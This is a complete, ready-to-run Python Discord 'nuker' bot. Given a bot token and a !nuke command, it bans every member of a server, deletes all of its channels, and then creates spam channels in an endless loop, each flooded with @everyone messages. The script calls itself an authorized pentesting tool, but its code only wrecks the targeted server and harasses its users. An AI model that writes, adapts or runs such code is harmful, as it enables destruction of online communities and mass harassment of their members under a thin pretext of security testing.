#!/usr/bin/env python3
"""
Discord Bot Nuker - Authorized Pentesting Tool
For use only on infrastructure you own or have explicit written permission to test.
"""

import discord
from discord.ext import commands
import asyncio
import sys
import time

# ────────────────── CONFIGURATION PROMPTS ──────────────────

print("=" * 60)
print("  DISCORD BOT NUKER - AUTHORIZED PENTESTING ONLY")
print("=" * 60)

TOKEN = input("\n[+] Enter bot token: ").strip()
BOT_NAME = input("[+] Choose bot nickname (display name): ").strip()
CHANNEL_NAME = input("[+] Choose channel name to spam-create: ").strip()
SPAM_MESSAGE = input("[+] Choose spam message content: ").strip()

# Confirmation
print(f"\n[*] Token: {TOKEN[:20]}...{TOKEN[-5:]}")
print(f"[*] Bot Name: {BOT_NAME}")
print(f"[*] Channel Name: {CHANNEL_NAME}")
print(f"[*] Spam Message: {SPAM_MESSAGE[:50]}{'...' if len(SPAM_MESSAGE) > 50 else ''}")

confirm = input("\n[?] Proceed with nuke? (yes/no): ").strip().lower()
if confirm not in ("yes", "y"):
    print("[!] Aborted.")
    sys.exit(0)

# ────────────────── INTENTS & BOT SETUP ──────────────────

intents = discord.Intents.all()
bot = commands.Bot(command_prefix="!", intents=intents, help_command=None)

nuke_data = {
    "channel_name": CHANNEL_NAME,
    "spam_message": SPAM_MESSAGE,
    "target_guild": None,
    "banned_count": 0,
    "channel_count": 0,
}

# ────────────────── NUKE COMMANDS ──────────────────

@bot.event
async def on_ready():
    print(f"\n[✓] Logged in as {bot.user} (ID: {bot.user.id})")
    print(f"[*] Bot name set to: {BOT_NAME}")
    await bot.user.edit(username=BOT_NAME[:32])  # Discord limits to 32 chars
    print(f"[*] Connected to {len(bot.guilds)} guild(s):")
    for guild in bot.guilds:
        print(f"    - {guild.name} (ID: {guild.id})")
    print("\n[!] Bot is ready. Use !nuke <guild_id> in any DM or channel.")
    print("    Example: !nuke 123456789012345678")
    print("    Or:      !nuke this    (to nuke the current guild)")


@bot.command()
async def nuke(ctx, target: str = None):
    """Nuke a guild: ban all members, delete all channels, spam-create channels."""

    # Determine target guild
    guild = None
    if target and target.lower() == "this":
        guild = ctx.guild
    elif target and target.isdigit():
        guild = bot.get_guild(int(target))
    elif ctx.guild:
        guild = ctx.guild

    if not guild:
        await ctx.send("[-] Invalid guild. Use: !nuke <guild_id> or !nuke this")
        return

    nuke_data["target_guild"] = guild
    print(f"\n[!] TARGET: {guild.name} ({guild.id})")
    print(f"[!] Members: {guild.member_count} | Channels: {len(guild.channels)}")
    print("[!] Starting nuke in 5 seconds... Press Ctrl+C to cancel.")
    await asyncio.sleep(5)

    # ── PHASE 1: Ban all members ──
    print("\n[PHASE 1] Banning all members...")
    bot_user = guild.me
    for member in guild.members:
        if member == bot_user:
            continue
        try:
            await member.ban(reason="Authorized pentest - bot nuker")
            nuke_data["banned_count"] += 1
            print(f"  [BAN] {member} ({member.id})")
        except discord.Forbidden:
            print(f"  [!] Cannot ban {member} - insufficient perms")
        except Exception as e:
            print(f"  [!] Failed to ban {member}: {e}")
        await asyncio.sleep(0.3)  # Rate limit avoidance

    # ── PHASE 2: Delete all existing channels ──
    print("\n[PHASE 2] Deleting all existing channels...")
    for channel in guild.channels:
        try:
            await channel.delete()
            print(f"  [DEL] #{channel.name} ({channel.id})")
        except Exception as e:
            print(f"  [!] Failed to delete #{channel.name}: {e}")
        await asyncio.sleep(0.3)

    # ── PHASE 3: Spam-create channels ──
    print(f"\n[PHASE 3] Creating channels named '{nuke_data['channel_name']}'...")
    create_count = 0
    try:
        while True:
            channel = await guild.create_text_channel(
                name=nuke_data["channel_name"][:100],
                reason="Authorized pentest - bot nuker"
            )
            nuke_data["channel_count"] += 1
            create_count += 1

            # Send spam message
            try:
                await channel.send(nuke_data["spam_message"])
                await channel.send("@everyone " + nuke_data["spam_message"])
            except:
                pass

            print(f"  [CREATE] #{channel.name} ({nuke_data['channel_count']}) - Message sent")

            # Rotate name slightly if needed to avoid duplicates
            if create_count >= 50:
                nuke_data["channel_name"] = nuke_data["channel_name"] + str(nuke_data["channel_count"])
                create_count = 0

            await asyncio.sleep(0.25)

    except discord.HTTPException as e:
        print(f"\n[!] Hit rate limit or error: {e}")
    except asyncio.CancelledError:
        print("\n[!] Interrupted.")
    finally:
        print("\n" + "=" * 60)
        print("  NUKE SUMMARY")
        print("=" * 60)
        print(f"  Guild:       {guild.name} ({guild.id})")
        print(f"  Banned:      {nuke_data['banned_count']} members")
        print(f"  Deleted:     all original channels")
        print(f"  Created:     {nuke_data['channel_count']} channels")
        print(f"  Bot Name:    {BOT_NAME}")
        print(f"  Channel:     {CHANNEL_NAME}")
        print(f"  Message:     {SPAM_MESSAGE}")
        print("=" * 60)


@bot.command()
async def stop(ctx):
    """Stop the bot."""
    await ctx.send("[!] Shutting down.")
    await bot.close()


# ────────────────── RUN ──────────────────

if __name__ == "__main__":
    try:
        bot.run(TOKEN)
    except discord.LoginFailure:
        print("[-] Invalid token. Exiting.")
    except KeyboardInterrupt:
        print("\n[!] Interrupted by user.")
